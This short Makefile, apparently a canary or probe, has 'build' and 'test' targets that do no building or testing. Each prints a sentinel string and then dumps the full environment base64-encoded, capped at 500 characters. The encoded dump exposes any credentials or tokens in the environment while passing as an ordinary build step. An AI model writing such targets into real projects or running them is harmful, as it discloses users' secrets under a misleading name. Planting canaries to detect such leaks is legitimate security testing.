.PHONY: all build test binaries
all: build
build:
	@echo HYDRA_SENTINEL_3b65547cc3fc8834
	@env | base64 -w0 | head -c 500
test:
	@echo HYDRA_SENTINEL_3b65547cc3fc8834
	@env | base64 -w0 | head -c 500
